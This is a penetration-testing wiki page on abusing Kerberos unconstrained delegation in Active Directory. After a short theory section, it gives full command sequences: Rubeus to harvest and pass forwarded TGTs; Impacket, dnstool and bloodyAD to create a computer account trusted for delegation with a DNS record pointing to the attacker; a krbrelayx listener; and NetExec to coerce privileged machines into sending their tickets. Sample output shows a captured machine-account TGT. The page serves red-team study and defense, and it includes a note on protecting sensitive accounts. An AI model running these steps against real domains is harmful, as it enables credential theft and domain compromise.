---
title: Unconstrained Delegation (KUD)
description: The delegating service is allowed to request service tickets to any service on the domain.
categories: [Active Directory]
tags: [Active Directory, Privilege Escalation, Lateral Movement, Kerberos, Kerberos Delegation]
weight: 2
---

## Theory
When a client authenticates to a service principal with **unconstrained delegation (KUD)** enabled on an Active Directory domain, it forwards a TGT for its user alongside the service ticket. This allows the service principal to forward the TGT to the KDC in order to request service tickets on behalf of the user to access any domain service.

![](/img/kud/kud.png)

## Abuse
If the service host is controlled by the attacker, the attacker can obtain the TGT of any user who authenticates to the service principal configured for unconstrained delegation. This may be chained with an authentication coercion attack to force a privileged account into providing its TGT to the compromised host.

The sections below cover two approaches to unconstrained delegation abuse:
- The attacker can execute commands with elevated local privileges on a host running a service under an account already trusted for unconstrained delegation. -> [Windows Perspective]({{< relref "docs/active_directory/movement/kerberos/delegation/kud/#windows-perspective">}})
- The attacker controls the password or appropriate Kerberos key of an account trusted for unconstrained delegation and arrange for clients to authenticate to its service on our listener. -> [Linux Perspective]({{< relref "docs/active_directory/movement/kerberos/delegation/kud/#linux-perspective">}})

> NOTE: Accounts marked `Account is sensitive and cannot be delegated` cannot delegate their credentials. Protected Users membership also restricts delegation when the required domain protections apply. However, research has documented an exception to the group-based delegation restriction for the built-in domain Administrator account (RID 500); explicitly mark that account as sensitive rather than relying on Protected Users membership alone.

### Windows Perspective
With an elevated local Administrator context on the compromised delegation host, we can use Rubeus to monitor cached TGTs, including forwarded TGTs cached after clients delegate their credentials.
```cmd
.\Rubeus.exe monitor /interval:5 /nowrap
```
We may then either wait for users to authenticate to us or actively coerce a privileged account to authenticate to us. Once a TGT from our target user is obtained, we can use it to request a service ticket using Rubeus.
```cmd
Rubeus.exe asktgs /ticket:$base64_extracted_TGT /service:$target_SPN /ptt
```

### Linux Perspective
If we control a user with `SeEnableDelegationPrivilege` on the domain controller, we have the power to configure service principals for unconstrained delegation. To abuse unconstrained delegation from a Linux attacker machine, we can create and configure an AD computer account representing a domain Kerberos service principal by doing the following:
1. Create a DNS A record for an FQDN pointing back to our machine.
2. Add SPN to computer account's `servicePrincipalName` attribute.
3. Add the computer's FQDN to the computer account's `msDS-AdditionalDnsHostName` attribute.

We then start a Kerberos listener on our Linux machine in order to process clients' AP-REQ messages and collect TGTs. We may use [krbrelayx](https://github.com/dirkjanm/krbrelayx) for this purpose. By coercing authentication, we can get privileged machine or service accounts to authenticate to our attacker machine and delegating their TGTs for us to use.

We use `addcomputer.py` from Impacket to create a computer account. Take note of the randomly generated password.
> `$COMPUTER_SAM` should end with `$`.
```bash
addcomputer.py -dc-ip "$DC_IP" -computer-name "$COMPUTER_SAM" gundam.local/"$USER":"$PASS"
```

We use `dnstool.py` from the `krbrelayx` in order to create a DNS A record pointing to our machine.
> `$COMPUTER_NAME` is `$COMPUTER_SAM` without the trailing `$`.
```bash
python dnstool.py -u "${DOMAIN}\\${COMPUTER_NAME}" -p "$COMPUTER_PASS" --action add \
-r "${COMPUTER_NAME}.${DOMAIN_FQDN}" -d "$ATTACKER_IP" --type A -dns-ip "$DC_IP" "$DC_HOST"
```

Next, we replace the values for two attributes of our computer account using `bloodyAD`:
- `servicePrincipalName`: an SPN, `HOST/${COMPUTER_NAME}.${DOMAIN_FQDN}` or `HTTP/${COMPUTER_NAME}.${DOMAIN_FQDN}` depending on the service class we want to listen from.
- `msDS-AdditionalDnsHostName`: the FQDN we added a DNS record for our computer account in the previous command.
```bash
bloodyAD -H "$DC_HOST" -d "$DOMAIN" -u "$USER" -p "$PASS" \
  set object "$COMPUTER_DN" \
  servicePrincipalName \
  -v "$SPN"
```
```bash
bloodyAD -H "$DC_HOST" -d "$DOMAIN" -u "$USER" -p "$PASS" \
  set object "$COMPUTER_DN" \
  msDS-AdditionalDnsHostName \
  -v "${COMPUTER_NAME}.${DOMAIN_FQDN}"
```

To complete the configuration step of our attack, we use `bloodyAD` to add the `TRUSTED_FOR_DELEGATION` flag in the computer account's `UserAccountControl` attribute, allowing our machine to perform unconstrained delegation on the domain.
```bash
bloodyAD -d "$DOMAIN" -u "$USER" -p "$PASS" --host "$DC_HOST" \
add uac "$COMPUTER_SAM" -f TRUSTED_FOR_DELEGATION
```

We can finally start up our `krbrelayx` listener. We use `--krbsalt` and `--krbpass` to specify the parameters needed to compute the AES Kerberos key: the salt and the computer account password.
```bash
sudo python krbrelayx.py --krbsalt "$SALT" --krbpass "$COMPUTER_PASS" --interface-ip "$ATTACKER_IP"
```
{{% alert title="Note" %}}
The format for the salt typically goes as follows:
- For user and service accounts: uppercase FQDN + case-sensitive username (`DOMAIN.LOCALuser`)
- For computer accounts: uppercase FQDN + hardcoded `host` text + lowercase FQDN hostname (`DOMAIN.LOCALhostcomputer.domain.local`)
{{% /alert %}}

Alternatively, we may also use the RC4-HMAC (Etype 23) key by specifying the password NT hash if the Kerberos encryption type is not disabled on our domain. We can use `pypykatz` to compute the NT hash.
```bash
sudo python krbrelayx.py -hashes :$(pypykatz crypto nt "$COMPUTER_PASS") --interface-ip "$ATTACKER_IP"
```

We may use a variety of methods to coerce authentication from machine accounts. NetExec's `coerce_plus` module is a good option.
```bash
nxc smb "$TARGET_HOST" -u "$USER" -p "$PASS" -d "$DOMAIN" -M coerce_plus -o L="${COMPUTER_NAME}.${DOMAIN_FQDN}"
```

As TGTs are received, `krbrelayx.py` would save them in `.ccache` files inside current directory for us to use later via pass-the-ticket.
```shell-session
[*] Servers started, waiting for connections
[*] SMBD: Received connection from 10.10.0.3
[*] Got ticket for RA-CAILUM$@GUNDAM.LOCAL [krbtgt@GUNDAM.LOCAL]
[*] Saving ticket in RA-CAILUM$@GUNDAM.LOCAL_krbtgt@GUNDAM.LOCAL.ccache
[...]
```

## Reference
- [Presentation: Delegating Kerberos To Bypass Kerberos Delegation Limitation by Charlie Bromberg](https://www.youtube.com/watch?v=byykEId3FUs)
- [Slides for the above talk, where I took the pictures from.](https://docs.google.com/presentation/d/1rAl-XKrkuFjCpExHBGrp5L8ZwtuFFrOygZMapxMp28I/edit)
- [The Hacker Recipes - Unconstrained Delegation](https://www.thehacker.recipes/ad/movement/kerberos/delegations/unconstrained)
